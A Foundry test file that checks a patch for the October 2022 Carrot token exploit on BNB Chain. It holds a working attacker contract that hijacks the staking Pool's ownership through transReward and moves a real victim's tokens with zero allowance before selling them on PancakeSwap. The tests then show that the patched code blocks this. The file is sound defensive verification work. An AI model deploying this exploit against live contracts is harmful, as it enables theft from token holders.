// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Carrot token (BSC, Oct 2022).
//
// The fix (patch/fix.diff) is the security part of the token Carrot redeployed after the
// exploit: transReward(bytes) is gone (its one internal use calls ILP(pool).getReward()
// directly), _beforeTransfer no longer grants _isExcludedFromFee to the Pool's owner, and
// transferFrom always subtracts the allowance. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/token.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-Carrot_exp --match-path test/Carrot_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
}

interface ICarrotLike is IERC20Like {
    function transReward(bytes memory data) external;
}

interface IOwnableLike {
    function owner() external view returns (address);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

ICarrotLike constant CARROT = ICarrotLike(0xcFF086EaD392CcB39C49eCda8C974ad5238452aC);
IERC20Like constant BUSDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IRouterLike constant PS_ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant POOL = 0x6863b549bf730863157318df4496eD111aDFA64f;
address constant PAIR = 0xF34c9a6AaAc94022f96D4589B73d498491f817FA;
address constant VICTIM = 0x00B433800970286CF08F34C96cf07f35412F1161;
address constant POOL_OWNER = 0x8958c8689d325fd9e2a1EDE3D5dC1aCFCfb65742; // legitimate Pool owner, an EOA
uint256 constant STEAL_AMOUNT = 310_344_736_073_087_429_864_760;

/// The DeFiHackLabs attack from test/Carrot_exp.sol (inline in its test contract there),
/// moved into its own contract so it can run against both versions.
contract CarrotAttacker {
    function run() external {
        // Step 1: make this contract the Pool's owner through the token's relay.
        CARROT.transReward(abi.encodeWithSelector(0xbf699b4b, address(this)));
        // Step 2: take the victim's CARROT with zero allowance.
        CARROT.transferFrom(VICTIM, address(this), STEAL_AMOUNT);
        // Step 3: sell it for BUSD-T.
        CARROT.approve(address(PS_ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(CARROT);
        path[1] = address(BUSDT);
        PS_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            CARROT.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    /// Used by the defence-in-depth test: a contract that already owns the Pool tries the
    /// zero-allowance transferFrom on its own.
    function stealOnly() external {
        CARROT.transferFrom(VICTIM, address(this), STEAL_AMOUNT);
    }
}

contract CarrotPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcff086ead392ccb39c49ecda8c974ad5238452ac.hex";
    uint256 constant POOL_OWNER_SLOT = 5; // the Pool's owner, per the vulnerable trace

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_055_611);
        // anvil_state.json stores the Pool owner (an EOA on BSC: nonce 14, no code) with code
        // 0x00. The Pool's ownership setter behaves differently when its owner has code, so
        // the original attack reverts on this dump. Restore the on-chain fact (no code).
        vm.etch(POOL_OWNER, "");
        vm.label(address(CARROT), "CARROT");
        vm.label(address(BUSDT), "BUSDT");
        vm.label(address(PS_ROUTER), "PS_ROUTER");
        vm.label(PAIR, "CARROT_BUSDT_PAIR");
        vm.label(POOL, "Pool");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(address(CARROT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original token the attack takes the victim's CARROT and drains the pair.
    function test_vulnerable_stealsCarrotAndDrainsPair() public {
        uint256 victimBefore = CARROT.balanceOf(VICTIM);
        uint256 pairBusdtBefore = BUSDT.balanceOf(PAIR);
        CarrotAttacker attacker = new CarrotAttacker();
        attacker.run();

        uint256 profit = BUSDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSD-T", profit, 18);
        emit log_named_decimal_uint("vulnerable: victim CARROT lost", victimBefore - CARROT.balanceOf(VICTIM), 18);
        assertEq(IOwnableLike(POOL).owner(), address(attacker), "attacker took over the Pool");
        // 310,344.74 CARROT are taken; the sell then pays the victim its 1.5% first-level invite fee
        // (4,655.17 CARROT) back, because the stolen transfer made it the attacker's inviter.
        assertEq(victimBefore - CARROT.balanceOf(VICTIM), STEAL_AMOUNT - STEAL_AMOUNT / 1000 * 15, "victim lost its CARROT");
        assertEq(CARROT.allowance(VICTIM, address(attacker)), 0, "with no allowance");
        assertGt(profit, 31_000 ether, "pair drained");
        assertEq(pairBusdtBefore - BUSDT.balanceOf(PAIR), profit);
    }

    /// The patched token: the same attack reverts on its first call and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address poolOwnerBefore = IOwnableLike(POOL).owner();
        uint256 victimBefore = CARROT.balanceOf(VICTIM);
        uint256 pairBusdtBefore = BUSDT.balanceOf(PAIR);
        CarrotAttacker attacker = new CarrotAttacker();

        vm.expectRevert(bytes("")); // no function matches transReward's selector any more
        attacker.run();

        emit log_named_address("patched: Pool owner after", IOwnableLike(POOL).owner());
        emit log_named_decimal_uint("patched: victim CARROT", CARROT.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker BUSD-T", BUSDT.balanceOf(address(attacker)), 18);
        assertEq(IOwnableLike(POOL).owner(), poolOwnerBefore, "Pool owner unchanged");
        assertEq(CARROT.balanceOf(VICTIM), victimBefore, "victim keeps its CARROT");
        assertEq(CARROT.balanceOf(address(attacker)), 0);
        assertEq(BUSDT.balanceOf(address(attacker)), 0, "no profit");
        assertEq(BUSDT.balanceOf(PAIR), pairBusdtBefore, "pair keeps its BUSD-T");
    }

    /// Defence in depth: even a contract that owns the Pool (here forced with vm.store) gets
    /// no fee exemption and cannot spend the victim's CARROT without an allowance.
    function test_patched_poolOwnerCannotSkipAllowance() public {
        _applyPatch();
        CarrotAttacker attacker = new CarrotAttacker();
        vm.store(POOL, bytes32(POOL_OWNER_SLOT), bytes32(uint256(uint160(address(attacker)))));
        assertEq(IOwnableLike(POOL).owner(), address(attacker), "attacker owns the Pool");

        uint256 victimBefore = CARROT.balanceOf(VICTIM);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds allowance"));
        attacker.stealOnly();
        assertEq(CARROT.balanceOf(VICTIM), victimBefore, "victim keeps its CARROT");
    }

    /// transferFrom still works for an approved spender and spends exactly the allowance.
    function test_patched_transferFromSpendsAllowance() public {
        _applyPatch();
        address spender = makeAddr("spender");
        address recipient = makeAddr("recipient");
        uint256 amount = 1_000 ether;

        vm.prank(VICTIM);
        CARROT.approve(spender, 3_000 ether);

        uint256 victimBefore = CARROT.balanceOf(VICTIM);
        vm.prank(spender);
        assertTrue(CARROT.transferFrom(VICTIM, recipient, amount));
        assertEq(CARROT.balanceOf(VICTIM), victimBefore - amount, "victim debited");
        assertEq(CARROT.balanceOf(recipient), amount, "recipient credited (wallet transfer, no tax)");
        assertEq(CARROT.allowance(VICTIM, spender), 2_000 ether, "allowance spent");

        vm.prank(spender);
        vm.expectRevert(bytes("ERC20: transfer amount exceeds allowance"));
        CARROT.transferFrom(VICTIM, recipient, 2_000 ether + 1);
    }

    /// An honest holder can still sell through PancakeSwap: the router's transferFrom spends
    /// the approved amount, the sell tax is taken and the pair pays out BUSD-T.
    function test_patched_honestSellStillWorks() public {
        _applyPatch();
        uint256 amount = 10_000 ether;
        uint256 victimBefore = CARROT.balanceOf(VICTIM);
        uint256 busdtBefore = BUSDT.balanceOf(VICTIM);

        vm.startPrank(VICTIM);
        CARROT.approve(address(PS_ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = address(CARROT);
        path[1] = address(BUSDT);
        PS_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, VICTIM, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: honest seller BUSD-T received", BUSDT.balanceOf(VICTIM) - busdtBefore, 18);
        assertEq(CARROT.balanceOf(VICTIM), victimBefore - amount, "seller debited exactly the sold amount");
        assertGt(BUSDT.balanceOf(VICTIM), busdtBefore, "sell paid out");
        assertEq(CARROT.allowance(VICTIM, address(PS_ROUTER)), 0, "router spent the approved amount");
    }
}
